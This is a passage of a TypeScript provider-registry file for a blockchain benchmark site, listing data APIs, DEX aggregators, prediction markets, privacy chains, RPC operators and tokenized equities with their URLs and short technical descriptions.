/**
 * Provider registry. Optional enrichment for each provider slug that
 * appears in one or more benchmark specs.
 *
 * The registry is purely additive. Providers without an entry still
 * render at /providers/<slug>, they just lack the description, URL,
 * and Twitter handle. Add a new entry when onboarding a provider.
 *
 * Keep descriptions sober and technical. One or two short sentences,
 * factual, no marketing adjectives. Twitter handle without the URL.
 */

/**
 * Provider registry. Optional enrichment for each provider slug that
 * appears in one or more benchmark specs.
 *
 * The registry is purely additive. Providers without an entry still
 * render at /providers/<slug>, they just lack the description, URL,
 * and Twitter handle. Add a new entry when onboarding a provider.
 *
 * Keep descriptions sober and technical. One or two short sentences,
 * factual, no marketing adjectives. Twitter handle without the URL.
 */

/**
 * A statement the provider makes about itself that no harness can measure:
 * swap insurance, confidentiality, whether users are shielded from
 * questionable liquidity. Aurora asked for exactly these, and they are real
 * properties, but they are not measurements.
 *
 * Three fields a measurement does not need, all required: where we read it,
 * when we last looked, and the provider's own words for it. The product page
 * renders all three under a heading that says the provider is speaking, and
 * flags a claim nobody has re-checked in six months. See lib/provider-claims.ts.
 *
 * A claim never enters a benchmark, never ranks anything, and never moves a
 * leader. If a property can be probed, probe it and publish the measurement
 * instead; this is only for the ones that cannot.
 */
export type ProviderClaim = {
  /** What the claim is about. "Swap insurance", "Confidentiality". */
  label: string;
  /** The provider's position, in plain words, no superlatives. */
  value: string;
  /** https URL where this was read. An unsourced claim is a rumour. */
  source: string;
  /** YYYY-MM-DD the source was last checked by a human. */
  verifiedAt: string;
};

type ProviderRegistryEntry = {
  /**
   * Optional since 2026-10-09, for the opposite reason to `description`
   * below. A sweep of all 341 published URLs found domains that had simply
   * died since someone added them: NXDOMAIN, a refused connection, a
   * certificate for another host. Nothing in the build ever fetches these, so
   * a link rots silently and we keep serving it as the product's official
   * site. Dropping the field is better than publishing a dead destination,
   * and it keeps the entry's description and Twitter handle.
   *
   * getProviderRegistry already coerced a rejected URL to "" at the access
   * boundary, so every render site had to cope with a falsy url anyway.
   */
  url?: string;
  /**
   * Optional since 2026-10-09. It used to be required, which meant a provider
   * could not get its official link published without someone also writing a
   * sober one-liner for it, and 192 product pages were shipping with no
   * outbound link at all as a result. A verified URL is worth publishing on
   * its own; the description is enrichment and can follow.
   *
   * Every consumer guards it. The product page skips the paragraph, the
   * metadata builder falls back to the rank sentence, and /compare passes it
   * through as an optional prop.
   */
  description?: string;
  twitter?: string;
  /**
   * A referral link the provider gave us, used ONLY as the href of the
   * product page's outbound link. `url` stays the canonical address shown
   * as the link text and served in the API, citations and structured data,
   * the same rule utm.ts follows for the utm tag. The rendered href still
   * goes through outboundHref, so it carries both the provider's referral code
   * and our utm_source. Rendered with rel="sponsored".
   */
  referralUrl?: string;

  // Optional rich content surfaced on the product detail page when present.
  // Every field is independently optional; the page renders only the
  // sections that have data, so partial enrichment is safe.
  longDescription?: string;
  chains?: string[];
  features?: string[];
  pricing?: string;
  founded?: number;
  docs?: string;
  github?: string;
  blog?: string;

  /** Parent product slug when this entry is a sub-product of a broader
   * brand (e.g. helius-sender → helius). The product page surfaces a
   * "Part of <parent>" badge and the parent page lists its sub-products.
   * Sub-products keep their own bench rankings — this is editorial
   * cross-linking, not data merging. */
  parent?: string;

  /** Provider statements we cannot measure, each with a source and a date.
   *  Rendered in their own section, never mixed with measured columns.
   *  See lib/provider-claims.ts for the rules and the staleness window. */
  claims?: ProviderClaim[];
};

export const PROVIDER_REGISTRY: Record<string, ProviderRegistryEntry> = {
  thorchain: {
    url: "https://thorchain.org",
    description:
      "Cross-chain liquidity protocol settling native swaps between Bitcoin, Ethereum, Zcash and others without wrapped assets. Streams large swaps into hundreds of sub-swaps to cut slippage, trading time for price.",
  },

  xmr: {
    url: "https://www.getmonero.org",
    description:
      "Privacy chain using ring signatures, stealth addresses and confidential amounts, where every transaction is private by default rather than by choice.",
  },
  firo: {
    url: "https://firo.org",
    description:
      "Privacy chain built on the Lelantus Spark protocol, offering direct anonymous payments without a trusted setup.",
  },
  pivx: {
    url: "https://pivx.org",
    description:
      "Proof-of-stake chain with optional shielded transactions based on the Sapling protocol.",
  },
  wow: {
    url: "https://wownero.org",
    description:
      "A Monero fork with no premine and a fixed supply, sharing Monero's ring signature and stealth address privacy.",
  },
  part: {
    url: "https://particl.io",
    description:
      "Privacy-focused chain and marketplace offering transparent, blind and anonymous transaction modes on the same ledger.",
  },
  "part-blind": {
    url: "https://particl.io",
    description:
      "Particl's blind transaction mode, which hides amounts using Confidential Transactions on the same chain as its transparent mode.",
  },

  maya: {
    url: "https://www.mayaprotocol.com",
    description:
      "Cross-chain liquidity protocol forked from THORChain, settling native swaps between Bitcoin, Ethereum, Dash, Zcash and others without wrapped assets. Its ZEC pool carried about half the protocol's volume in October 2026.",
  },
  dash: {
    url: "https://www.dash.org",
    description:
      "Payments-focused fork of Bitcoin with a masternode layer, offering optional coin mixing through CoinJoin and near-instant settlement via InstantSend.",
  },
  zec: {
    url: "https://z.cash",
    description:
      "Privacy chain using zk-SNARKs, where balances can be held transparently or in a shielded pool. Shielded addresses and amounts never appear on the public ledger.",
  },

  // Rollup-as-a-service operator. Runs the Katana public RPC that Katana's own
  // network documentation lists alongside the official and Tenderly endpoints.
  conduit: {
    url: "https://www.conduit.xyz",
    description:
      "Rollup-as-a-service platform that deploys and operates OP Stack and Arbitrum Orbit chains, including the public RPC endpoints for several of the networks it hosts.",
    twitter: "@conduitxyz",
  },

  // ─── Cosmos RPC operators (chain-hunt sweep 2026-10-07) ───────
  // New to the site with ZIGChain, Agoric, XPLA and XRPL EVM. Each runs a
  // keyless public Tendermint RPC that answered our probe before inclusion.
  cumulo: {
    url: "https://cumulo.pro",
    description:
      "Validator operator running public Tendermint RPC endpoints for Cosmos SDK chains, including XRPL EVM.",
    twitter: "@cumulo_pro",
  },
  numia: {
    url: "https://numia.xyz",
    description:
      "Cosmos data and infrastructure provider. Runs public Tendermint RPC endpoints for several Cosmos SDK chains alongside its indexing products.",
    twitter: "@NumiaData",
  },
  stakeangle: {
    url: "https://stakeangle.com",
    description:
      "Validator operator publishing free Tendermint RPC endpoints for the Cosmos chains it validates.",
  },

  // ─── AI labs (bench 284) ──────────────────────────────────────
  // These four entries are the labs whose models Recall Labs runs in its
  // weekly spot-trading arena. The row on the bench is an agent, never a
  // product these labs sell: Recall writes the harness, the prompt and the
  // execution, and the model is the one part it swaps. Nothing here is a
  // claim about a lab's own trading product, because none of them ship one.
  openai: {
    url: "https://openai.com",
    description:
      "AI lab behind the GPT model family. Appears on OpenChainBench only through Recall Labs' trading arena, where GPT-5.2 drives two of the eight agents.",
    twitter: "@OpenAI",
    docs: "https://platform.openai.com/docs",
  },
  anthropic: {
    url: "https://www.anthropic.com",
    description:
      "AI lab behind the Claude model family. Appears on OpenChainBench only through Recall Labs' trading arena, where Opus 4.5 and Sonnet 4.5 each drive one agent.",
    twitter: "@AnthropicAI",
    docs: "https://docs.anthropic.com",
  },
  "google-deepmind": {
    url: "https://deepmind.google",
    description:
      "Google's AI lab, behind the Gemini model family. Appears on OpenChainBench only through Recall Labs' trading arena, where Gemini 3 Pro drives two of the eight agents.",
    twitter: "@GoogleDeepMind",
    docs: "https://ai.google.dev/docs",
  },
  xai: {
    url: "https://x.ai",
    description:
      "AI lab behind the Grok model family. Appears on OpenChainBench only through Recall Labs' trading arena, where Grok 4 drives two of the eight agents.",
    twitter: "@xai",
    docs: "https://docs.x.ai",
  },

  // ─── Data aggregator APIs ─────────────────────────────────────
  birdeye: {
    url: "https://birdeye.so",
    description:
      "Birdeye is a multichain on-chain market data platform covering Solana and EVM chains, with token analytics, OHLCV, trader tooling and a trades WebSocket. Its head lag is measured on the per-token trades stream its own token pages hold.",
    twitter: "@birdeye_so",
    docs: "https://docs.birdeye.so",
  },
  mobula: {
    url: "https://mobula.io",
    description:
      "Onchain data aggregator covering 80+ chains. WebSocket fast-trade feed, REST market and metadata, wallet portfolio APIs. Its swap endpoint routes multi-hop across named pools, so it is typed as an aggregator on the quote benches.",
    twitter: "@MobulaIO",
  },
  codex: {
    url: "https://www.codex.io",
    description:
      "Onchain market data API for EVM and Solana. GraphQL and WebSocket feeds for tokens, pairs, trades, and pricing.",
    twitter: "@trycodex",
  },
  geckoterminal: {
    url: "https://www.geckoterminal.com",
    description:
      "DEX data terminal by CoinGecko covering 200+ chains. REST API for pools, tokens, trades, and OHLCV.",
    twitter: "@GeckoTerminal",
  },
  papertrade: {
    url: "https://papertrade.xyz",
    description:
      "Synthetic perpetuals on Hyperliquid with two markets, BTC and ETH, at up to 1000x. Positions face a single house LP rather than an order book, and there are no open, close or funding fees.",
  },
  moon: {
    url: "https://moon.com",
    description:
      "Off-chain house venue for up or down bets on crypto, equities, commodities and forex at 1x to 1000x. A bet pays 1% of the wager to open and at least 10% of the profit on a win, and closes once it has lost the whole wager.",
    docs: "https://help.moon.com",
  },
  jupiter: {
    url: "https://jup.ag",
    description:
      "Solana swap aggregator. REST APIs for quotes, swap routing, price, and token lists across Solana DEXs.",
    twitter: "@JupiterExchange",
  },
  raydium: {
    url: "https://raydium.io",
    description:
      "Solana AMM with both standard constant-product pools and concentrated liquidity (CLMM). Trade API exposes single-venue swap quotes and route construction over Raydium-owned liquidity only. Not an aggregator.",
    twitter: "@RaydiumProtocol",
  },
  openocean: {
    url: "https://app.openocean.finance",
    description:
      "Multi-chain DEX aggregator. v4 swap API quotes and routes across EVM chains and Solana, aggregating across multiple AMMs with gas-aware path selection.",
    twitter: "@OpenOceanGlobal",
  },
  moralis: {
    url: "https://moralis.com",
    description:
      "Multi-chain Web3 data API across EVM chains and Solana. REST endpoints for tokens, NFTs, wallets, balances, and prices.",
    twitter: "@MoralisWeb3",
  },
  helius: {
    url: "https://www.helius.dev",
    description:
      "Solana RPC and data provider. Enhanced transactions, webhooks, DAS API for assets, and standard JSON-RPC.",
    twitter: "@heliuslabs",
  },
  zerion: {
    url: "https://zerion.io/api",
    description:
      "Wallet data API behind the Zerion app. Transactions, balances, positions and portfolio across 25+ chains, sub-second indexing claims, free tier at 60k calls/month.",
    twitter: "@zerion",
  },
  allium: {
    url: "https://www.allium.so",
    description:
      "Enterprise blockchain data platform. Real-time wallet and activity APIs across 100+ chains, plus SQL analytics; serves institutional data teams.",
    twitter: "@alliumlabs",
  },
  goldrush: {
    url: "https://goldrush.dev",
    description:
      "Multi-chain wallet data API by Covalent. Transactions, balances and NFT data across 100+ chains with a unified schema; free tier at 100k credits/month.",
    twitter: "@GoldRush_dev",
  },
  dune: {
    url: "https://dune.com",
    description:
      "Onchain analytics platform. SQL-queryable indexed data across EVM chains and Solana, public dashboards, plus the Sim REST API for wallet balances, transactions, token info, holders, and DeFi positions across 60+ EVM mainnets.",
    twitter: "@DuneAnalytics",
  },
  coinpaprika: {
    url: "https://coinpaprika.com",
    description:
      "Independent crypto market data API. Token prices, OHLCV, exchange tickers, and contract/platform lookups across 300+ supported chains. Public free tier with no auth.",
    twitter: "@coinpaprika",
  },
  serialized: {
    url: "https://serialized.xyz",
    description:
      "Onchain market data and token security API for trading apps. Own indexers across 18 EVM chains plus Solana, REST plus a single-connection WebSocket for trades and token updates.",
    longDescription:
      "Serialized runs its own indexers rather than reselling a third-party pipeline, and scopes coverage deliberately narrow: 18 EVM chains plus Solana, weighted toward venues where launchpad and memecoin flow actually lands (Base, BNB, Solana, HyperEVM, Abstract, Monad, MegaETH, Plasma, Tempo, Arc, Robinhood Chain). The surface splits into market data (token details, price, stats, OHLCV from 1s, trades tape, pools, screener, Axiom-style launchpad lifecycle filters), wallet analytics (positions, PnL, closed positions, transfers, funding, an identity graph behind wallet profiles), and token security (holder concentration, sniper and bundler share, LP burn and lock state, plus a separate async contract-audit engine). Streams run over one WebSocket at wss://ws.serialized.xyz/v1/stream, billed per connection-minute rather than per message. On Base the trade tape emits preconfirmed flashblock trades ahead of the block timestamp.",
    twitter: "@serializedaudit",
    docs: "https://docs.serialized.xyz",
    chains: [
      "ethereum",
      "base",
      "bnb",
      "arbitrum",
      "avalanche",
      "solana",
      "abstract",
      "hyperevm",
      "ink",
      "story",
      "xlayer",
      "plasma",
      "unichain",
      "monad",
      "megaeth",
      "tempo",
      "robinhood",
      "arc",
      "stable",
    ],
    features: [
      "Token details, price, windowed stats and OHLCV from 1s to 1M",
      "Trades tape with maker resolution, sniper/pro-trader/wash badges",
      "Wallet positions, realized and unrealized PnL, funding and transfers",
      "Token security: holder concentration, sniper and bundler share, LP burn and lock",
      "Async contract audit engine across 18 EVM chains",
      "Launchpad lifecycle filters over ~90 launchpads",
      "WebSocket streams for trades, token updates and pool updates",
    ],
    pricing:
      "Credit-metered. Free 15k credits/month, Starter 150k, Growth 2M, Enterprise unlimited. Most endpoints cost 1 credit; token/security costs 10 and a fresh contract audit 750.",
  },
  metastreams: {
    url: "https://metastreams.io",
    description:
      "Real-time on-chain market data API for spot, perps and prediction markets. REST token endpoints plus a WebSocket stream of trades filtered by chain and pool.",
    longDescription:
      "Metastreams streams enriched on-chain market data over one WebSocket (wss://api.metastreams.io/v1/stream): a spot.trades channel takes chain and pool filters, so a subscriber receives only the pools it asked for. The REST side (api.metastreams.io/v1/tokens) returns token price, market cap, liquidity, holders, security flags and metadata (logo, description, socials) in one call. Auth is a Bearer API key.",
    docs: "https://docs.metastreams.io",
    chains: ["solana", "bnb", "base", "robinhood"],
    features: [
      "WebSocket spot.trades stream filtered by chain and pool",
      "Token endpoint with price, liquidity, holders, security and metadata",
      "Token metadata: logo, description, twitter and website",
    ],
  },
  dexpaprika: {
    url: "https://dexpaprika.com",
    description:
      "DEX data API by the CoinPaprika team. REST endpoints for pools, OHLCV candles, trades, and token prices across 35+ blockchains. No auth required on the public tier.",
    longDescription:
      "DexPaprika is CoinPaprika's dedicated DEX pool indexer, built as a standalone product separate from the market-data API. It exposes REST endpoints for pool discovery, OHLCV candles, live trade feeds, and token prices across 35+ EVM and non-EVM chains. The public tier requires no API key, making it practical for prototyping and open-source tooling. Because DexPaprika is purpose-built for DEX data, its network list reflects actual pool-indexing depth rather than the broader chain coverage of the parent CoinPaprika market-data API.",
    twitter: "@coinpaprika",
    docs: "https://api.dexpaprika.com",
    parent: "coinpaprika",
    features: [
      "Pool discovery and search across 35+ chains",
      "OHLCV candles for any DEX pair",
      "Live trade feed per pool",
      "Token price derived from on-chain DEX data",
      "No API key required on public tier",
    ],
  },
  "btb-finance": {
    url: "https://btb.finance",
    description:
      "DeFi data API over REST and MCP. Wallet balances, DeFi positions, pools, lending and staking rates, and token checks across EVM chains, Solana and Sui, with a public tier that needs no key.",
    docs: "https://btb.finance/developers",
  },
  coinstats: {
    url: "https://coinstats.app",
    description:
      "Portfolio tracker and market data API. REST endpoints for prices, exchanges, NFTs, and wallet balances across 100+ blockchains. Consumer app + paid API tiers.",
    twitter: "@CoinStats",
  },
  bitculator: {
    url: "https://bitculator.com",
    description:
      "Crypto market data API. Coin prices are volume-weighted averages across 16 exchange adapters, served over REST with markets, exchanges, liquidations and historical candles.",
    twitter: "@bitculator",
  },

  // ─── NFT data APIs (bench 040) ────────────────────────────────
  alchemy: {
    url: "https://www.alchemy.com",
    description:
      "Web3 infrastructure provider offering NFT API, RPC nodes, and blockchain data APIs. Multi-chain EVM coverage.",
    twitter: "@AlchemyPlatform",
  },
  opensea: {
    url: "https://opensea.io",
    description:
      "NFT marketplace and data API. Multi-chain support for ERC721/ERC1155 collection metadata and trading data.",
    twitter: "@opensea",
  },

  // ─── EVM swap aggregators / RFQ / routers (bench 002) ─────────
  nordstern: {
    url: "https://nordstern.finance",
    description:
      "EVM DEX aggregator. Routes across major DEXs on 121 chains from a single integration, quoted without a key or registration. Described by its own site as integrate once, access all major DEXs.",
  },
  kyberswap: {
    url: "https://kyberswap.com",
    description:
      "EVM DEX aggregator by Kyber Network. Pathfinder routes across 420+ liquidity sources on 17+ EVM chains, splitting trades atomically for best net output after gas.",
    twitter: "@KyberNetwork",
  },
  paraswap: {
    url: "https://www.velora.xyz",
    description:
      "DEX aggregator and DeFi middleware layer. The Augustus Router splits orders across AMMs, PMMs, and direct pools on 10+ EVM chains to minimize price impact and gas costs. Also offers a developer SDK for integrating best-execution routing into dApps and wallets.",
    twitter: "@paraswap",
    longDescription:
      "ParaSwap aggregates liquidity from Uniswap, Curve, Balancer, AAVE, and dozens of other AMMs and market makers via its Augustus Router. Trades are split across multiple paths atomically, selecting the combination that maximises net output after gas. ParaSwap also runs a delta trading layer: a private RFQ network where professional market makers post competitive quotes for large orders, bypassing on-chain pools entirely. The SDK and API are used by Ledger Live, Safe, and other wallets as the routing engine behind their swap UI.",
    docs: "https://developers.paraswap.network",
  },
  bebop: {
    url: "https://bebop.xyz",
    description:
      "Gasless RFQ DEX aggregating onchain and offchain liquidity. Bebop Router and the JAM just-in-time auction model combine market-maker quotes with onchain pools across multiple EVM chains.",
    twitter: "@bebop_dex",
  },
  cow: {
    url: "https://cow.fi",
    description:
      "CoW Protocol settles trades via batch auctions with coincidence-of-wants matching, MEV protection, and solver competition. CoW Swap is the reference frontend; the protocol settles flow from many integrators.",
    twitter: "@CoWSwap",
  },
  enso: {
    url: "https://www.enso.build",
    description:
      "DeFi shared engine that maps onchain interactions into composable actions. The Route API computes optimal multi-step paths across protocols and chains, abstracting approvals, swaps, vault entries, and bridges into a single call.",
    twitter: "@EnsoBuild",
  },
  trnch: {
    url: "https://trnch.fun",
    description:
      "Aggregator for Robinhood Chain, chain ID 4663, and no other chain. Its bot API polls several routers and returns the best, and it refuses outright to quote a token its own agent classifies as a rug, honeypot or imitation.",
    twitter: "@trnchfun",
    longDescription:
      "Trnch quotes Robinhood Chain by polling several routers and returning the best, naming each one it asked and whether that route was usable. Before it polls anyone it screens the token with its own agent, TIA, and answers a refusal rather than a price when that screen fails; it publishes the honeypots and rugs that screen identifies at trnch.fun/tia. This site measures that refusal on the token sellability bench, where a low score means the router declined to route into tokens an independent simulation could not sell back out of, and measures its quote and its latency on the two aggregator boards. The 0.5% it takes is reported per route in the quote response, and measured against a direct KyberSwap quote on the same pair at the same moment on 2026-11-02 the gap was 49.3 to 51.2 basis points, so the declaration matches what it costs.",
  },
  bubblemaps: {
    url: "https://bubblemaps.io",
    description:
      "Token holder visualization and an address label graph. The maps are the product traders know; the Data API also answers a label and entity for a single address, on a custom plan.",
    twitter: "@bubblemaps",
    docs: "https://docs.bubblemaps.io",
    longDescription:
      "Bubblemaps draws the holder graph of a token, clustering wallets that move together, and the labels on those nodes come from a database it describes as 1B+ identified addresses. This site measures that database directly through the Data API's address metadata endpoint, which returns a label, an entity id and whether the address is a contract, a CEX or a DEX. One thing shapes how that reads on the wallet labeling bench: the endpoint takes an address and no chain, so an address that exists on several chains gets a single answer. Measured here on 2026-11-09, WETH on Base returns Mantle and the Venus Comptroller on BNB returns Ethereum Foundation Congress, both being addresses shared across chains. Their chain list also advertises TON while the address endpoint rejects a TON address, so six of that bench's eleven chains are in scope for them.",
  },
  route: {
    url: "https://route.fun",
    description:
      "Swap router for Robinhood Chain, chain ID 4663, and no other chain. route.fun is the swap interface; the partner API quotes and builds a swap in one request and is key-gated.",
    twitter: "@routedotfun",
    longDescription:
      "Route routes swaps across Robinhood Chain liquidity, which spans Uniswap v3 and v4 pools including hooked ones, Pons launchpad pools and oracle-priced prop AMMs. It serves one chain, so it has no cross-chain path selection to do and its quote endpoint answers from a single network. The partner API at partners.route.fun takes a Bearer key and returns a quote and a built transaction together, rather than quoting and building in two calls. Route publishes that swap fees and token creator fees fund ROUTE buybacks, ROUTE/USDG liquidity and its treasury; that is the project's own statement about its economics and nothing here measures it.",
    docs: "https://docs.route.fun",
  },
  lcx: {
    url: "https://dex.lcx.com",
    description:
      "Non-custodial DEX aggregator on 22 EVM chains. Its swap API returns a quote and the calldata for the user to sign; it holds no funds.",
    twitter: "@lcx",
    docs: "https://dex.lcx.com/docs/introduction",
  },

  // ─── Prediction markets (bench 028) ───────────────────────────
  polymarket: {
    url: "https://polymarket.com",
    description:
      "The largest crypto prediction market, settled on Polygon via UMA optimistic oracle. CLOB-style order book hosted on the Polymarket gateway with sub-second publish latency for live odds.",
    twitter: "@Polymarket",
  },
  kalshi: {
    url: "https://kalshi.com",
    description:
      "CFTC-regulated US prediction market exchange. REST trade API (trade-api/v2) with documented per-tier rate limits; the market data WebSocket requires authentication.",
    twitter: "@Kalshi",
  },
  limitless: {
    url: "https://limitless.exchange",
    description:
      "Prediction market on Base mixing CLOB and AMM markets, from 5-minute crypto markets to long-dated events. Public REST API, rate limits undocumented.",
    twitter: "@trylimitless",
  },
  manifold: {
    url: "https://manifold.markets",
    description:
      "Play-money prediction market with AMM-based binary and multiple-choice markets. Documented public API at 500 requests per minute per IP, bots explicitly welcome.",
    twitter: "@ManifoldMarkets",
  },
  myriad: {
    url: "https://myriad.markets",
    description:
      "AMM prediction market with a keyless public REST API budgeted at 30 requests per 10 seconds. No order book endpoint and no public WebSocket.",
    twitter: "@MyriadMarkets",
  },
  predictit: {
    url: "https://www.predictit.org",
    description:
      "CFTC-regulated US political prediction market. Real-money contracts on US elections, legislation and political events. REST API returns market data without authentication; rate-limited to 5 requests per minute.",
    twitter: "@PredictIt_",
    longDescription:
      "PredictIt operates under a CFTC no-action letter and is limited to US political event contracts. Each market is capped at $850 per person per contract. The public REST API at predictit.org/api/marketdata provides market and contract data without authentication but enforces a 5 request per minute rate limit per IP.",
    features: ["US political markets", "CFTC no-action letter", "Public API", "No auth required for market data"],
    docs: "https://www.predictit.org/api/marketdata/all",
    founded: 2014,
  },
  smarkets: {
    url: "https://smarkets.com",
    description:
      "UK-regulated peer-to-peer betting exchange with a public CLOB REST API. Covers political, sports and entertainment markets. No authentication required for market data including full order book quotes.",
    twitter: "@SmarketsHQ",
    longDescription:
      "Smarkets is an FCA-regulated UK betting exchange offering peer-to-peer markets on political outcomes, sports and entertainment. The REST API at api.smarkets.com/v3 exposes full order book data (bids and offers) per market contract without authentication. Political market coverage includes UK and US elections with real orderbook depth.",
    features: ["CLOB order book", "Political and sports markets", "FCA-regulated UK exchange", "No auth for market data"],
    docs: "https://docs.smarkets.com",
    founded: 2010,
  },

  // ─── Prediction markets, bench 277 cohort ─────────────────────
  // Added 2026-09-23 with bench 277. Every one is classified
  // "Prediction Market" by DefiLlama, which is also where their open
  // interest is read from. They are not all the same product: two are
  // sportsbooks, one is a liquidity layer other front ends draw on, and
  // one trades fantasy player shares rather than event outcomes. The
  // descriptions say which, because the category label does not.
  rain: {
    url: "https://www.rain.one",
    description:
      "Prediction market protocol on Arbitrum with user-created markets and tradable options. No public REST API; open interest is read from the DefiLlama protocol aggregate.",
    twitter: "@Rain__Protocol",
    chains: ["Arbitrum"],
    github: "https://github.com/rain1-labs",
  },
  "predict-fun": {
    url: "https://predict.fun",
    description:
      "Prediction market on BNB Chain covering sports, crypto and world events. Pays yield on collateral backing open positions rather than leaving it idle.",
    twitter: "@predictdotfun",
    chains: ["BNB Chain"],
    docs: "https://docs.predict.fun",
  },
  opinion: {
    url: "https://app.opinion.trade",
    description:
      "Prediction exchange on BNB Chain trading macroeconomic releases, forecasts and news as standardized contracts, resolved through its own on-chain oracle.",
    twitter: "@opinionlabsxyz",
    chains: ["BNB Chain"],
    docs: "https://docs.opinion.trade",
  },
  "sport-fun": {
    url: "https://pro.sport.fun",
    description:
      "Fantasy football market on Base: users trade fractional shares in individual players whose value tracks real match performance, collateralized in a USDC-pegged unit. Classified as a prediction market by DefiLlama, though it trades player shares rather than binary event outcomes.",
    twitter: "@sportfun",
    chains: ["Base"],
    docs: "https://docs.sport.fun",
  },
  augur: {
    url: "https://augur.net",
    description:
      "The original on-chain prediction market, live on Ethereum since 2018. Permissionless market creation with reporter-based resolution and no cap on position size.",
    twitter: "@AugurProject",
    chains: ["Ethereum"],
    github: "https://github.com/AugurProject",
    founded: 2015,
  },
  "levr-bet": {
    url: "https://levr.bet",
    description:
      "Prediction markets on Monad offering 2x to 5x leverage on single-game sports lines.",
    twitter: "@Levr_Bet",
    chains: ["Monad"],
  },
  predictstreet: {
    url: "https://adipredictstreet.com",
    description:
      "Binary YES/NO outcome exchange on ADI Chain covering sports and general events. Every position is fully collateralized in USDC.e and settled on-chain.",
    twitter: "@Predictstreet",
    chains: ["ADI Chain"],
    docs: "https://docs.adipredictstreet.com",
  },
  pascal: {
    url: "https://www.pascal.trade",
    description:
      "Non-custodial prediction market exchange on Solana.",
    twitter: "@pascaldottrade",
    chains: ["Solana"],
    docs: "https://docs.pascal.trade",
  },
  overtime: {
    url: "https://www.overtimemarkets.xyz",
    description:
      "On-chain sportsbook and digital options venue built on the Thales contracts, running across six chains with Chainlink feeds for settlement and AMM-backed liquidity pools rather than a book.",
    twitter: "@Overtime_io",
    chains: ["Optimism", "Arbitrum", "Polygon", "Base", "Ethereum", "BNB Chain"],
    docs: "https://docs.overtime.io",
    github: "https://github.com/thales-markets",
  },
  trueo: {
    url: "https://trueo.com",
    description:
      "Yield-bearing prediction market on Base. Each market commits its title, resolution criteria and approved sources on-chain at launch, and resolves through an optimistic oracle with bonded disputes. No public REST or GraphQL API; the deployment, including TruthMarketManager, is published and markets are enumerable from it on-chain.",
    twitter: "@Trueo_",
    chains: ["Base"],
    docs: "https://docs.trueo.com",
    github: "https://github.com/trueo-protocol",
    longDescription:
      "Trueo settles binary outcome markets on Base through an optimistic oracle: an outcome is proposed against a bond, and anyone may dispute it within the challenge window, with an Oracle Council and a set of attesters backing resolution. Collateral held against open positions earns yield rather than sitting idle. Contract addresses are published at docs.trueo.com/deployments, including TruthMarketManager at 0x61A98Bef11867c69489B91f340fE545eEfc695d7, whose clones are the individual markets; there is no REST or GraphQL API and no subgraph, so OpenChainBench reads Trueo through the DefiLlama protocol aggregate. Trueo announced on 2026-09-21 that it is migrating the protocol to Ethereum mainnet while Base continues to trade, settle and redeem.",
    features: [
      "Optimistic oracle with bonded disputes",
      "Resolution criteria committed on-chain at launch",
      "Yield on collateral backing open positions",
      "No public API; contracts published",
    ],
  },
  azuro: {
    url: "https://azuro.org",
    description:
      "Liquidity and infrastructure layer for on-chain betting rather than a venue of its own: front ends draw on its Liquidity Tree pool design. Live on six chains, so its open interest aggregates the apps built on it.",
    twitter: "@azuroprotocol",
    chains: ["Polygon", "Base", "Chiliz", "Linea", "Arbitrum", "Gnosis"],
    docs: "https://gem.azuro.org",
    github: "https://github.com/Azuro-protocol",
  },

  // ─── Solana transaction landing services ──────────────────────
  jito: {
    url: "https://www.jito.wtf",
    description:
      "Solana MEV infrastructure. Block Engine runs an off-chain tip auction for atomic bundles, the oldest production transaction-landing service on Solana.",
    twitter: "@jito_labs",
  },
  "helius-sender": {
    url: "https://www.helius.dev/docs/sending-transactions/sender",
    description:
      "Helius transaction sender for Solana. Dual-path submission to Jito and SWQoS staked validators from 7 regional endpoints, no API credit cost.",
    twitter: "@heliuslabs",
    parent: "helius",
  },
  nozomi: {
    url: "https://www.temporal.xyz/services/nozomi",
    description:
      "Solana transaction landing service by Temporal Labs. Direct-to-leader submission from 9 colocated regions, tip paid only on successful landing.",
    twitter: "@temporal_xyz",
  },
  leorpc: {
    url: "https://leorpc.com",
    description:
      "LeoRPC is a community Solana RPC operation exposing a publicly documented FREE tier through a query key, one of the few remaining keyless ways to read Solana mainnet.",
  },
  carbium: {
    url: "https://carbium.sh",
    description:
      "Solana mainnet RPC, WebSocket subscriptions and a Yellowstone gRPC stream behind one key, with a quote API on the same endpoint. Its no-key endpoint serves getSlot and a short list of other read methods at 30 calls a minute per IP address. Served from a single region, Switzerland.",
    docs: "https://carbium.sh/docs",
    github: "https://github.com/carbium-sh",
    twitter: "@carbiumio",
    chains: ["solana"],
  },
  aapl: {
    url: "https://www.apple.com",
    description:
      "Apple tokenized equity measured across issuers on the RWA benchmarks: Robinhood's token on Robinhood Chain (Uniswap v4 vs USDG) and Backed's xStock on Solana (Jupiter executable mid vs USDC), each tracked live against the real market price.",
  },
  nvda: {
    url: "https://www.nvidia.com",
    description:
      "Nvidia tokenized equity measured across issuers on the RWA benchmarks: Robinhood's token on Robinhood Chain (Uniswap v4 vs USDG) and Backed's xStock on Solana (Jupiter executable mid vs USDC), each tracked live against the real market price.",
  },
  googl: {
    url: "https://www.google.com",
    description:
      "Alphabet tokenized equity measured across issuers on the RWA benchmarks: Robinhood's token on Robinhood Chain (Uniswap v4 vs USDG) and Backed's xStock on Solana (Jupiter executable mid vs USDC), each tracked live against the real market price.",
  },
  tsla: {
    url: "https://www.tesla.com",
    description:
      "Tesla tokenized equity measured across issuers on the RWA benchmarks: Robinhood's token on Robinhood Chain (Uniswap v4 vs USDG) and Backed's xStock on Solana (Jupiter executable mid vs USDC), each tracked live against the real market price.",
  },
  pltr: {
    url: "https://www.palantir.com",
    description:
      "Palantir tokenized equity measured across issuers on the RWA benchmarks: Robinhood's token on Robinhood Chain (Uniswap v4 vs USDG) and Backed's xStock on Solana (Jupiter executable mid vs USDC), each tracked live against the real market price.",
  },
  meta: {
    url: "https://www.meta.com",
    description:
      "Meta Platforms tokenized equity measured across issuers on the RWA benchmarks: Robinhood's token on Robinhood Chain (Uniswap v4 vs USDG) and Backed's xStock on Solana (Jupiter executable mid vs USDC), each tracked live against the real market price.",
  },
  amd: {
    url: "https://www.amd.com",
    description:
      "AMD tokenized equity issued by Robinhood on Robinhood Chain (contract 0x86923f96303D656E4aa86D9d42D1e57ad2023fdC), trading against USDG on Uniswap v4 around the clock. OpenChainBench measures its live price deviation from the real market on the tokenized stock peg benchmark.",
  },
  msft: {
    url: "https://www.microsoft.com",
    description:
      "Microsoft tokenized equity measured across issuers on the RWA benchmarks: Robinhood's token on Robinhood Chain (Uniswap v4 vs USDG) and Backed's xStock on Solana (Jupiter executable mid vs USDC), each tracked live against the real market price.",
  },
  amzn: {
